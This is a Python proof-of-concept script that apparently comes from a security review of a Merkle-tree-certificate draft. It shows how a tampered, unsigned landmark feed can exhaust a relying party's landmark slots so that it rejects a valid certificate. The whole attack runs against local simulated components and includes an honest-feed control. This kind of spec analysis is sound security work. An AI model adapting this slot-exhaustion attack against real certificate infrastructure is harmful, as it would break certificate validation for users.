#!/usr/bin/env python3
"""PoC 10: Unsigned Landmark Feed Slot Exhaustion (Section 6.4.2 & 7.4).

Demonstrates that because landmark sequence metadata (landmark numbers and tree
sizes) is unsigned in draft-09 — Section 7.4 only checks subtree consistency
proofs against a cosigned reference checkpoint — a tampered landmark feed can
supply 169 valid 1-entry subtrees `[0,1)..[168,169)` that ALL pass real
Section 4.4.3 consistency proofs against the honest checkpoint!
Per Section 7.4 ("If the CA exceeds this bound, the relying party SHOULD
similarly discard the newest active landmarks to meet its limit"), the RP fills
all 169 active-landmark slots and discards real landmarks covering `[169, 1000)`,
breaking valid landmark-relative certificates.
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate
from ed25519_pure import Ed25519KeyPair
from mtc09 import (
    CosignerKey,
    LocalCA,
    LocalPushWitness,
    LocalRelyingParty,
    TrustAnchorID,
    TrustedSubtree,
    find_subtrees,
)


def run() -> dict:
    now = 1_796_000_000
    ca_id = TrustAnchorID.parse("32473.10")
    w_id = TrustAnchorID.parse("32473.1001")
    ca_kp = Ed25519KeyPair.deterministic("poc10-ca")
    w_kp = Ed25519KeyPair.deterministic("poc10-w1")

    ca = LocalCA(ca_id, ca_kp)
    w_key = CosignerKey(w_id, w_kp, role="witness")
    witness = LocalPushWitness(w_key, {ca_id.to_bytes(): ca_kp.public_key})

    # Honest CA logs 1,000 entries and creates 1 genuine landmark covering [0, 1000)
    # (Using a fast deterministic template for entries 0..999; real leaf at 500)
    target_idx = 500
    target_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc10-target-500").public_key,
        ["legit-500.example"],
        now - 60,
        now + 7 * 86400,
    )
    dummy_leaf_key = Ed25519KeyPair.deterministic("poc10-dummy").public_key
    dummy_tpl = LeafCertTemplate(
        ca_id.to_bytes(), dummy_leaf_key, ["bulk.example"], now - 60, now + 7 * 86400
    )
    dummy_entry = dummy_tpl.encode_tbs_log_entry_contents(ca.hash_fn)
    from mtc09 import MTCLogEntry

    dummy_raw = MTCLogEntry.tbs_cert_entry(dummy_entry).encode()
    log1 = ca.get_log(1)
    for i in range(1000):
        if i == target_idx:
            ca.append_leaf_cert(target_tpl)
        else:
            log1.append_entry(dummy_raw)
    assert log1.size == 1000

    # Honest CA + Witness cosign checkpoint (size=1000)
    cp = ca.sign_checkpoint(now)
    ok, _, w_cp_sig = witness.push_checkpoint(
        ca_id, 1, 1000, cp.root_hash, [], cp.ca_signature, now, now
    )
    assert ok and w_cp_sig is not None

    # Honest CA allocates real landmark 1 covering [0, 1000) -> subtrees [0, 512), [512, 1000)
    lm_real = log1.allocate_landmark(expiry=now + 7 * 86400)
    real_subtrees = log1.landmark_subtrees(lm_real.number)
    # Build genuine landmark-relative cert for entry 500 (lives in [0, 512), 0 cosignatures!)
    cert_500 = ca.build_certificate(target_tpl, 1, target_idx, 0, 512, cosignatures=[])

    # Tampered unsigned landmark feed injects 169 valid 1-entry subtrees [0,1)..[168,169)
    # ahead of the real covering subtrees for [169, 1000) (and/or [0, 1000))
    cap = 169  # Section 6.4.2 example: 7d / 1h + 1 = 169 active landmarks
    tampered_feed = []
    for i in range(cap):
        st = TrustedSubtree(1, i, i + 1, log1.tree.subtree_hash(i, i + 1))
        cproof = log1.tree.consistency_proof(1000, i, i + 1)
        tampered_feed.append((i + 1, i + 1, [(st, cproof)]))

    # Append the genuine remaining range [169, 1000) as landmark 170
    left_r, right_r = find_subtrees(cap, 1000)
    real_tail_items = []
    for s, e in (left_r, right_r):
        if s < e:
            real_tail_items.append(
                (
                    TrustedSubtree(1, s, e, log1.tree.subtree_hash(s, e)),
                    log1.tree.consistency_proof(1000, s, e),
                )
            )
    tampered_feed.append((cap + 1, 1000, real_tail_items))

    # Victim RP runs Section 7.4 ingestion with cap=169
    rp_victim = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
        max_active_landmarks=cap,
    )
    accepted, discarded = rp_victim.ingest_unsigned_landmark_feed(
        log_number=1,
        ref_size=1000,
        ref_root=cp.root_hash,
        ref_cosignatures=[cp.ca_signature, w_cp_sig],
        ref_timestamp=now,
        candidate_landmarks=tampered_feed,
    )
    assert accepted == 169 and discarded == 1

    # Victim RP now rejects genuine landmark-relative cert for entry 500!
    res_victim = rp_victim.verify_certificate(cert_500, now=now + 1)
    assert not res_victim.ok

    # Contrast: RP fed the untampered honest landmark [0, 1000) accepts cert_500 cleanly
    honest_feed = [
        (
            1,
            1000,
            [
                (st, log1.tree.consistency_proof(1000, st.start, st.end))
                for st in real_subtrees
            ],
        )
    ]
    rp_honest = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {w_key.id_bytes: (w_id, w_key.public_key)},
        quorum_threshold=1,
        max_active_landmarks=cap,
    )
    acc_h, disc_h = rp_honest.ingest_unsigned_landmark_feed(
        log_number=1,
        ref_size=1000,
        ref_root=cp.root_hash,
        ref_cosignatures=[cp.ca_signature, w_cp_sig],
        ref_timestamp=now,
        candidate_landmarks=honest_feed,
    )
    res_honest = rp_honest.verify_certificate(cert_500, now=now + 1)
    assert acc_h == 1 and disc_h == 0 and res_honest.ok and res_honest.mode == "landmark"

    return {
        "poc": "PoC 10: Unsigned Landmark Feed Slot Exhaustion",
        "rp_active_landmark_cap": cap,
        "bogus_1entry_subtrees_passed_consistency": accepted,
        "real_landmarks_discarded": discarded,
        "victim_rp_accepts_honest_landmark_cert_500": res_victim.ok,
        "untampered_rp_accepts_honest_landmark_cert_500": res_honest.ok,
    }


def main() -> int:
    res = run()
    print(f"[PASS] {res['poc']}")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
